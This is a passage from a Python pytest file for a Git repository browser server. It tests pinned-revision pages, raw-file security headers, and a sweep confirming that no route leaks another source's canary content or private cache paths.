        for name in (*server.PIN_STARTUP_SCRIPTS, *server.SOURCE_ROUTE_STARTUP_SCRIPTS)
    ]
    assert added == ["/static/git-path.js", "/static/source-qualified.js"]
    assert sorted(pin) == sorted(folder + added)
    assert not set(added) & set(folder)


@needs_node
def test_a_pins_page_without_its_codec_stops_and_says_so(
    served: tuple[TestClient, _Origin],
) -> None:
    # A pin's page names and addresses every file through the GitPath codec. If that
    # startup script did not arrive, a row would show its wire for a name and a link
    # would address another file. The page's own scripts, run whole: with the codec
    # they start the tree; without it they say the page did not load and ask for
    # nothing.
    client, _origin = served
    shell = client.get("/view/").text
    loaded = check_startup_scripts.run_startup_session(shell, "/view/")
    assert loaded["errors"] == []
    assert loaded["alerts"] == []
    assert loaded["requested"] == []
    assert "/api/tree" in loaded["fetches"]

    codec = re.search(r'\n *<script src="/static/git-path\.js[^"]*"></script>', shell)
    assert codec is not None
    without = check_startup_scripts.run_startup_session(shell.replace(codec.group(0), ""), "/view/")
    assert (
        without["alerts"]
        == ["This page did not load completely. Reload the page to try again."] * 2
    )
    assert without["fetches"] == []
    assert without["requested"] == []
    assert len(without["errors"]) == 1
    assert "git-path.js did not load on a pinned revision's page" in without["errors"][0]


def test_tree_file_and_raw_answer_from_the_pinned_tree(
    served: tuple[TestClient, _Origin],
) -> None:
    client = served[0]
    tree = client.get("/api/tree", params={"depth": "1"}).json()
    assert tree["subject"] == "git_revision"
    assert sorted(node["name"] for node in tree["tree"]) == [
        "README.md",
        "data.json",
        "images",
        "page.html",
        "style.css",
    ]

    readme = client.get("/api/file", params={"path": _wire("README.md")}).json()
    assert readme["kind"] == "markdown"
    assert readme["content"].startswith("# Pinned")

    html = client.get("/api/file", params={"path": _wire("page.html")}).json()
    assert [view["id"] for view in html["views"]] == ["source"]

    image = client.get("/raw", params={"path": _wire("images/logo.png")})
    assert image.status_code == 200
    assert image.content == _PNG
    assert image.headers["content-type"] == "image/png"
    assert image.headers["content-security-policy"] == _RAW_CSP_NO_SCRIPTS
    assert image.headers["x-content-type-options"] == "nosniff"

    page = client.get("/raw", params={"path": _wire("page.html")})
    assert page.status_code == 200
    assert page.headers["content-type"].startswith("text/html")
    assert page.headers["content-security-policy"] == _RAW_CSP_NO_SCRIPTS


def test_the_raw_path_form_is_an_honest_refusal_on_a_pin(
    served: tuple[TestClient, _Origin],
) -> None:
    """A relative reference inside a raw pinned document reaches a typed refusal (mb-g5je).

    The refusal comes before the path is read, so one pin answers for a file beside the
    document, the document, a wire, and a nested path.
    """

    client = served[0]
    for path in ("style.css", "page.html", _wire("style.css"), "images/logo.png"):
        response = client.get(f"/raw/{path}")
        assert response.status_code == 409, path
        assert response.json() == {
            "error": "This is not available here.",
            "detail": "source does not support raw_document_path",
            "code": "unsupported_for_subject",
            "capability": "raw_document_path",
        }
        assert response.headers["content-security-policy"] == _RAW_CSP_NO_SCRIPTS
        assert response.headers["x-content-type-options"] == "nosniff"


def test_history_commit_and_comparison_work_on_a_served_pin(
    served: tuple[TestClient, _Origin],
) -> None:
    client, origin = served
    repo = client.get("/api/git/repo").json()
    assert repo["head"]["revision"] == origin.second
    assert repo["head"]["detached"] is True

    log = client.get("/api/git/log", params={"limit": "10"}).json()
    assert [commit["id"] for commit in log["commits"]] == [origin.second, origin.first]

    detail = client.get(f"/api/git/commit/{origin.second}").json()
    assert detail["commit"]["subject"] == "second"
    changed = {entry["path"] for entry in detail["files"]}
    assert changed == {"README.md", "data.json"}

    comparison = client.get("/api/plugin/diff/comparison", params={"revision": origin.second})
    assert comparison.status_code == 200
    manifest = comparison.json()["manifest"]
    assert manifest["totals"]["files"] == 2
    assert {entry["new"]["path"] for entry in manifest["files"]} == {"README.md", "data.json"}


# ── Trust isolation ─────────────────────────────────────────────────


def _second_source(tmp_path: Path) -> _Origin:
    """Another cached source whose tree holds a canary the pin must never serve."""

    root = tmp_path / "other"
    work = root / "work"
    work.mkdir(parents=True)
    _git(work, "init", "-q", "-b", "topic")
    (work / "OTHER.md").write_text(f"{_OTHER_SOURCE_CANARY}\n", encoding="utf-8")
    (work / "README.md").write_text(f"{_OTHER_SOURCE_CANARY}\n", encoding="utf-8")
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "other")
    commit = _rev(work)
    origin = root / "origin.git"
    _git(work, "clone", "--bare", "--template=", "--", str(work), str(origin))
    return _Origin(path=origin, first=commit, second=commit)


def _probe_urls(
    route: Route, probes: tuple[str, ...], other_commit: str, pin_commit: str
) -> list[str]:
    """Every GET route, with each probe identity in its path parameter or query.

    A route without a path parameter gets the probe as ``path``, and also as every
    other identity a registered route reads from its query: the comparison
    hook's ``revision``, ``left``, ``right``, and ``file``.
    """

    path = route.path
    urls: list[str] = []
    for probe in probes:
        if "{" not in path:
            urls.append(f"{path}?path={probe}")
            urls.append(f"{path}?revision={other_commit}&file={probe}")
            urls.append(f"{path}?revision={pin_commit}&file={probe}")
            urls.append(f"{path}?left={other_commit}&right={pin_commit}&file={probe}")
            urls.append(f"{path}?left={pin_commit}&right={other_commit}")
            # A request the route's own validation refuses, for its error answer.
            urls.append(f"{path}?kind=bogus&limit=-1&depth=x&q=" + "q" * 300)
            continue
        filled = re.sub(r"\{revision\}|\{rest:path\}", other_commit, path)
        filled = re.sub(r"\{[^}]+\}", probe, filled)
        urls.append(filled)
    if path.startswith("/pull/"):
        # A pull-request address is a number: the page that says none is served.
        urls.append("/pull/7")
    return urls


# The routes that answer with the page, and where each source route's answer holds the
# status envelope: the status route's is the envelope, and the two POST routes carry it
# as ``status`` when they have one to give.
_PAGE_ROUTES = ("/view/{path:path}", "/commit/{rest:path}", "/pull/{rest:path}", "/pulls")
_STATUS_ROUTE = "/api/source/status"
_IDENTITY_ROUTE = "/api/identity"
_PIN_ROUTE = "/api/source/pin"
_REFRESH_ROUTE = "/api/source/refresh"
_STATUS_AT: dict[str, str | None] = {
    _STATUS_ROUTE: None,
    _PIN_ROUTE: "status",
    _REFRESH_ROUTE: "status",
}


@dataclass(frozen=True, slots=True)
class _ServedMirror:
    """What a served mirror's answers may name, and what no answer may."""

    origin: str
    location: str
    home: Path
    origin_path: Path
    store_key: str
    # What /api/identity calls the served mirror in full: the origin's path, then the ref.
    full_name: str

    def remainder(self, path: str, response: Any, *, commit: str) -> tuple[str, bool]:
        """The answer, headers and body, without the mirror's origin and location.

        A served mirror says where it is kept and what it mirrors (mb-fndz), and the
        rule is exact about where: the ``origin`` and ``location`` of the status
        envelope, wherever a source route answers with it, and the location attribute of
        the page's navigation heading. ``/api/identity``'s
        ``full_name`` names the origin too, as a window's full name, and not the location.
        Each is checked to be exactly that text and then taken out, so whatever is found
        in what is left stands somewhere the rule does not allow: another field, another
        route, an error message, a header. The second value says whether anything was
        taken out.
        """

        headers = "".join(f"{name}: {value}\n" for name, value in response.headers.items())
        text: str = response.text
        if path in _STATUS_AT:
            try:
                body = response.json()
            except ValueError:
                body = None
            member = _STATUS_AT[path]
            status = body if member is None else body.get(member) if body else None
            if isinstance(status, dict) and "subject" in status:
                named = (status.pop("origin"), status.pop("location"))
                assert named == (self.origin, self.location), (path, named)
                return headers + json.dumps(body), True
        if path == _IDENTITY_ROUTE and response.status_code == 200:
            identity = response.json()
            assert identity.pop("full_name") == self.full_name, path
            return headers + json.dumps(identity), True
        if path in _PAGE_ROUTES and response.status_code == 200:
            heading = (
                f' data-mirror-location="{self.location}" '
                'data-mirror-tip="Bare Git mirror with no checked-out files."'
            )
            assert text.count(heading) == 1, path
            return headers + text.replace(heading, ""), True
        return headers + text, False

    def assert_unnamed(self, path: str, response: Any, *, commit: str, where: object) -> bool:
        """Nothing of the cache or the origin stands outside the two allowed places.

        Not the application home or the origin's path, and not the parts a location is
        made of either: the store's key, or the name of the directory the stores are in.
        """

        rest, named = self.remainder(path, response, commit=commit)
        # The directory is probed as a path segment: "repos" is also the start of "repository",
        # which pages say freely.
        for private in (str(self.home), str(self.origin_path), self.store_key, "/repos/"):
            assert private not in rest, (private, where, response.status_code)
        return named


def test_a_served_pin_reads_nothing_outside_its_own_store(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Populated-cache isolation over HTTP (mb-99ub).

    A second source is acquired into the same home and the working directory holds a
    file too. Every registered GET route is asked for both, by display name and by
    GitPath wire, and for the other source's commit; no answer carries either canary.
    The cache records that name the other source are refused outright, and a request
    from the sandboxed preview origin cannot read ``/api`` at all.

    No answer names the application home or the served origin either, nor the store's
    key or the directory the stores are in, with one exception that is held to its exact
    form: the status envelope and the page's heading say where the served mirror is kept
    and what it mirrors, and the identity's full name what it mirrors
    (``_ServedMirror.remainder``). That covers each answer's
    headers as well as its body, the error answers of the GET routes, and what the two
    POST routes that change the served pin answer, their refusals included. A file's
    content, a listing, an error, and every other envelope still name no path.
    """

    home = _home(tmp_path, monkeypatch)
    # The diagnostic routes answer only when enabled, so enable them for the sweep.
    monkeypatch.setenv("METABROWSER_DEBUG", "1")
    other = _second_source(tmp_path)
    asyncio.run(acquire_source(_file_source(other.path), home=home))
    cwd = tmp_path / "cwd"
    cwd.mkdir()
    (cwd / "canary.md").write_text(f"{_WORKING_DIRECTORY_CANARY}\n", encoding="utf-8")
    (cwd / "OTHER.md").write_text(f"{_WORKING_DIRECTORY_CANARY}\n", encoding="utf-8")
    monkeypatch.chdir(cwd)

    origin = _origin(tmp_path / "mine")
    result = _serve(origin.url)
    assert result.exit_code == 0, result.output

    probes = ("canary.md", "OTHER.md", _wire("canary.md"), _wire("OTHER.md"))
    routes = [
        route
        for route in server.app.routes
        if isinstance(route, Route)
        and "GET" in (route.methods or set())
        and route.path.startswith(("/api/", "/raw", "/view", "/commit", "/pull", "/_debug"))
    ]
    probed = [
        (route, url)
        for route in routes
        for url in _probe_urls(route, probes, other.first, origin.second)
    ]
    expected = {
        "/api/file",
        "/raw",
        "/raw/{path:path}",
        "/api/tree",
        "/api/git/commit/{revision}",
        "/api/plugin/diff/comparison",
        "/_debug/inventory",
        _STATUS_ROUTE,
        *_PAGE_ROUTES,
    }
    assert expected <= {route.path for route in routes}
    # The served store's bare repository, from the origin's address alone. The home is
    # not under the user's home directory here, so the location is absolute and the
    # sweep below would find the home in any answer that named it.
    store_key = origin_identity(origin.url).store_key
    location = str(home / "repos" / store_key / "repository.git")
    assert Path(location, "HEAD").is_file()
    mirror = _ServedMirror(
        origin=origin.url,
        location=location,
        home=home,
        origin_path=origin.path,
        store_key=store_key,
        # The origin is outside the home directory, so its path is absolute; the sweep
        # reads every GET route before any switch, while `topic` is served.
        full_name=f"{origin.path.resolve()}@topic",
    )
    with TestClient(server.app) as client:
        # The probe can see a leak: the pin's own content does come back.
        own = client.get("/api/file", params={"path": _wire("README.md")})
        assert "Second revision." in own.json()["content"]
        assert client.get(f"/api/git/commit/{other.first}").status_code == 404
        # The provider diagnostic has no provider to report on a pin.
        assert client.get("/_debug/inventory").json()["capability"] == "filesystem"
        named: set[str] = set()
        errored: set[str] = set()
        for route, url in probed:
            response = client.get(url)
            assert _OTHER_SOURCE_CANARY not in response.text, url
            assert _WORKING_DIRECTORY_CANARY not in response.text, url
            assert str(other.path) not in response.text, url
            if mirror.assert_unnamed(route.path, response, commit=origin.second, where=url):
                named.add(route.path)
            if response.status_code >= 400:
                errored.add(route.path)
        # The exception was met: the status and each page did name the location, and the
        # identity the origin. And the sweep read error answers too, the listing's own
        # refusal among them.
        assert named == {_STATUS_ROUTE, _IDENTITY_ROUTE, *_PAGE_ROUTES}
        assert {"/api/source/refs", "/api/file", "/api/tree"} <= errored

        # The two routes that change what is served, with every kind of answer each
        # gives: a switch and its status, a selection the mirror lacks while the fetch
        # for it runs and after it ends, and each refusal.
        def post(path: str, body: object, *, commit: str) -> Any:
            response = client.post(path, json=body)
            if mirror.assert_unnamed(path, response, commit=commit, where=(path, body)):
                named.add(f"POST {path} {response.status_code}")
            return response

        def settled() -> None:
            deadline = time.monotonic() + 50
            while client.get(_STATUS_ROUTE).json()["refreshing"]:
                assert time.monotonic() < deadline, "the refresh did not finish"
                time.sleep(0.02)

        assert post(_REFRESH_ROUTE, {}, commit=origin.second).status_code in (200, 202)
        settled()
        assert post(_REFRESH_ROUTE, {"for": "branch"}, commit=origin.second).status_code == 400
        assert (
            post(_REFRESH_ROUTE, ["not", "an", "object"], commit=origin.second).status_code == 400
        )
        assert post(_PIN_ROUTE, {"ref": ":/first"}, commit=origin.second).status_code == 400
        assert post(_PIN_ROUTE, {}, commit=origin.second).status_code == 400
        assert post(_PIN_ROUTE, {"ref": "x" * 5000}, commit=origin.second).status_code == 413
        # A branch the mirror lacks: pending while the one fetch for it runs, then
        # refused in the route's own words, which is where an error message would leak.
        assert post(_PIN_ROUTE, {"ref": "gone"}, commit=origin.second).status_code == 202
        settled()
        missing = post(_PIN_ROUTE, {"ref": "gone"}, commit=origin.second)
        assert (missing.status_code, missing.json()["code"]) == (404, "selection_not_found")
        # Another cached source's commit is not in this store.
        assert post(_PIN_ROUTE, {"oid": other.first}, commit=origin.second).status_code in (
            202,
            404,
        )
        settled()
        switched = post(_PIN_ROUTE, {"oid": origin.first}, commit=origin.first)
        assert (switched.status_code, switched.json()["changed"]) == (200, True)
        # The page of the commit now served names it in the same two attributes.
        after = client.get("/view/")
        assert mirror.assert_unnamed(_PAGE_ROUTES[0], after, commit=origin.first, where="/view/")
        assert post(_PIN_ROUTE, {"oid": origin.second}, commit=origin.second).status_code == 200
        assert {
            f"POST {_REFRESH_ROUTE} 202",
            f"POST {_PIN_ROUTE} 202",
            f"POST {_PIN_ROUTE} 200",
        } <= named | {f"POST {_REFRESH_ROUTE} 200"}

        # The one POST that reads content: KPress rendering, by path and by source.
        for probe in probes:
            rendered = client.post("/api/kpress/render", json={"path": probe, "view": "document"})
            assert _OTHER_SOURCE_CANARY not in rendered.text, probe
            assert _WORKING_DIRECTORY_CANARY not in rendered.text, probe
            mirror.assert_unnamed("/api/kpress/render", rendered, commit=origin.second, where=probe)

        for route in ("/api/cache/layout", "/api/cache/sources", "/api/cache/stores"):
            refused = client.get(route)
            assert refused.status_code == 409, route
            assert refused.json()["capability"] == "cache_inspection"
        assert client.get("/api/cache/source/anything").status_code == 409

        # The preview frame's origin is opaque; nothing under /api answers it.
        for headers in ({"origin": "null"}, {"sec-fetch-site": "cross-site"}):
            for route in ("/api/source/status", f"/api/file?path={_wire('README.md')}"):
                assert client.get(route, headers=headers).status_code == 403, (route, headers)
